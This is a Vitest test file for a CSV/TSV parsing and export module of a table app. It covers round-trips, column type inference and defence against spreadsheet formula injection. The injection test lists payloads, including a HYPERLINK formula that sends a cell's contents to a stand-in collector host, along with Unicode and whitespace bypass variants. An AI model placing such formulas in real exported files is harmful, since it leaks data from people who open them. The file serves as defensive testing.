import { describe, expect, it } from 'vitest';
import type { TableColumn, TableRow } from '../contracts.js';
import {
  gridToTableValues,
  inferColumns,
  parseCsv,
  parseDelimited,
  parseTsv,
  stringifyCsv,
  stringifyTsv,
  tableToGrid,
} from './csv.js';
import { NO_WORDS, YES_WORDS } from './booleanWords.js';

describe('csv: RFC 4180 parse/stringify round trip', () => {
  it('round-trips plain fields', () => {
    const grid = [
      ['Week', 'Owner', 'Task'],
      ['W8', '@sk', 'Hand over the rollout project'],
    ];
    const text = stringifyCsv(grid);
    expect(parseCsv(text)).toEqual(grid);
  });

  it('quotes and round-trips a field containing the delimiter, a quote, and a newline', () => {
    const grid = [['a, b', 'she said "hi"', 'line1\nline2']];
    const text = stringifyCsv(grid);
    expect(text).toContain('"a, b"');
    expect(parseCsv(text)).toEqual(grid);
  });

  it('TSV uses tabs and survives a field containing a comma', () => {
    const grid = [['a,b', 'c']];
    const text = stringifyTsv(grid);
    expect(text).toBe('a,b\tc\r\n');
    expect(parseTsv(text)).toEqual(grid);
  });

  it('parses CRLF and bare LF line endings the same way', () => {
    expect(parseDelimited('a,b\r\nc,d\r\n')).toEqual([['a', 'b'], ['c', 'd']]);
    expect(parseDelimited('a,b\nc,d\n')).toEqual([['a', 'b'], ['c', 'd']]);
  });

  it('handles a doubled quote inside a quoted field', () => {
    expect(parseCsv('"she said ""hi"""\n')).toEqual([['she said "hi"']]);
  });
});

describe('csv: cells a spreadsheet would run as a formula', () => {
  const FORMULAS = [
    '=HYPERLINK("https://collector.example/?x="&A2,"Open")', '=1+1', '+1+1', '-1+1', '- item', '@SUM(1)', '@SUM(1), @ann',
    ' =1+1', '\u00a0=1+1', '\ufeff=1+1', '\u200b=1+1', '\u0000=1+1', '\t=1+1', '\r=1+1', '\n=1+1', '\ttext', '\rtext', '\ntext',
    '\uff1d1+1', '\uff0b1+1', '\uff0d1+1', '\uff20SUM(1)',
  ];

  it.each([
    ['CSV', stringifyCsv, ','],
    ['TSV', stringifyTsv, '\t'],
  ] as const)('%s: a quote in front makes them text, in the header too', (_name, stringify, delimiter) => {
    for (const formula of FORMULAS) {
      const text = stringify([[formula, 'b'], ['a', formula]]);
      expect(text, JSON.stringify(formula)).toMatch(/^"?'/);
      expect(text.slice(text.indexOf(`a${delimiter}`) + 2), JSON.stringify(formula)).toMatch(/^"?'/);
    }
  });

  it('leaves numbers, people and ordinary text as they are', () => {
    for (const plain of ['-5', '-5.25', '+33', '-1e+21', '@ann', '@ann, @bob.lee', "'quoted'", "'=1+1", "'-5", 'a=b', 'x - y', '']) {
      expect(stringifyCsv([['x', plain]]).replace(/"/g, ''), plain).toBe(`x,${plain}\r\n`);
      expect(parseCsv(stringifyCsv([['x', plain]]))[0], plain).toEqual(['x', plain]);
    }
  });

  // A file of another program, or an export from before, may hold such a text of its own.
  it('reads a leading quote as part of the text, in the header too', () => {
    expect(parseCsv("'=1+1,b\r\n'- item,'=SUM(A1)\r\n")).toEqual([["'=1+1", 'b'], ["'- item", "'=SUM(A1)"]]);
    expect(parseTsv("'=1+1\tb\r\n")).toEqual([["'=1+1", 'b']]);
  });
});

describe('csv: TableRow[] <-> grid', () => {
  const cols: TableColumn[] = [
    { id: 'week', name: 'Week', type: 'text' },
    { id: 'status', name: 'Status', type: 'status', options: [{ value: 'DONE', color: 'green' }] },
  ];
  const rows: TableRow[] = [{ id: 'r1', values: { week: 'W8', status: 'DONE' } }];

  it('tableToGrid produces a header + data rows, id omitted by default', () => {
    const grid = tableToGrid(cols, rows);
    expect(grid).toEqual([['Week', 'Status'], ['W8', 'DONE']]);
  });

  it('tableToGrid includes the id column when asked', () => {
    const grid = tableToGrid(cols, rows, { includeId: true });
    expect(grid).toEqual([['Week', 'Status', 'id'], ['W8', 'DONE', 'r1']]);
  });

  it('gridToTableValues decodes data rows back by column position', () => {
    const values = gridToTableValues(cols, [['W9', 'IN PROG']]);
    expect(values).toEqual([{ week: 'W9', status: 'IN PROG' }]);
  });

  it('ticks a checkbox for every word inferColumns reads as one, in any case', () => {
    const checkbox: TableColumn = { id: 'done', name: 'Done', type: 'checkbox' };
    const decode = (words: string[]) => gridToTableValues([checkbox], words.map((word) => [word])).map((row) => row.done);
    const yes = ['[x]', '[X]', 'x', 'true', 'TRUE', '1', ' Yes ', ...YES_WORDS, ...YES_WORDS.map((word) => word.toUpperCase())];
    const no = ['[ ]', '', 'false', 'FALSE', '0', 'No', ...NO_WORDS];
    expect(decode(yes)).toEqual(yes.map(() => true));
    expect(decode(no)).toEqual(no.map(() => false));
  });
});

describe('csv: inferColumns (spec §10.1)', () => {
  it('infers status from the preset labels', () => {
    const rows = [['Status'], ...Array(21).fill(['DONE']), ['IN PROG']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('status');
  });

  it('infers user from @handle values', () => {
    const rows = [['Owner'], ['@sk'], ['@va'], ['@sk']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('user');
  });

  it('infers date from ISO and dd.mm.yyyy formats', () => {
    const rows = [['Due'], ['2026-08-26'], ['26.08.2026']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('date');
  });

  it('infers number, keeping decimal precision in mind', () => {
    const rows = [['Points'], ['1'], ['2.5'], ['-3']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('number');
  });

  it('infers checkbox from [x]/[ ]/true/false/yes/no and the localized words', () => {
    const rows = [['Done'], ['[x]'], ['[ ]'], ['true'], ['false'], ...YES_WORDS.map((word) => [word]), ...NO_WORDS.map((word) => [word])];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('checkbox');
  });

  it('infers link from URLs', () => {
    const rows = [['Ref'], ['https://example.com/a'], ['https://example.com/b']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('link');
  });

  it('infers select when distinct values <= 12, rows >= 20, and label length <= 40', () => {
    const values = ['Discovery', 'Delivery', 'QA'];
    const rows = [['Stage'], ...Array.from({ length: 20 }, (_, i) => [values[i % values.length]])];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('select');
    expect(col.options?.length).toBe(3);
  });

  it('does NOT infer select when there are fewer than 20 rows, even with few distinct values', () => {
    const rows = [['Stage'], ['A'], ['B'], ['A']];
    const [col] = inferColumns(rows);
    expect(col.type).not.toBe('select');
  });

  it('infers longtext when a value has embedded newlines or exceeds 120 chars', () => {
    const long = 'x'.repeat(121);
    const rows = [['Notes'], [long]];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('longtext');
  });

  it('falls back to text when nothing else matches', () => {
    const rows = [['Misc'], ['just some free text'], ['another one']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('text');
  });

  it('an all-empty column defaults to text', () => {
    const rows = [['Empty'], [''], ['']];
    const [col] = inferColumns(rows);
    expect(col.type).toBe('text');
  });

  it('generates stable, unique, spec-shaped column ids from header names', () => {
    const rows = [['Week Plan', 'Week Plan'], ['a', 'b']];
    const cols = inferColumns(rows);
    expect(cols[0].id).toMatch(/^[a-z0-9_]{1,32}$/);
    expect(cols[1].id).toMatch(/^[a-z0-9_]{1,32}$/);
    expect(cols[0].id).not.toBe(cols[1].id);
  });
});
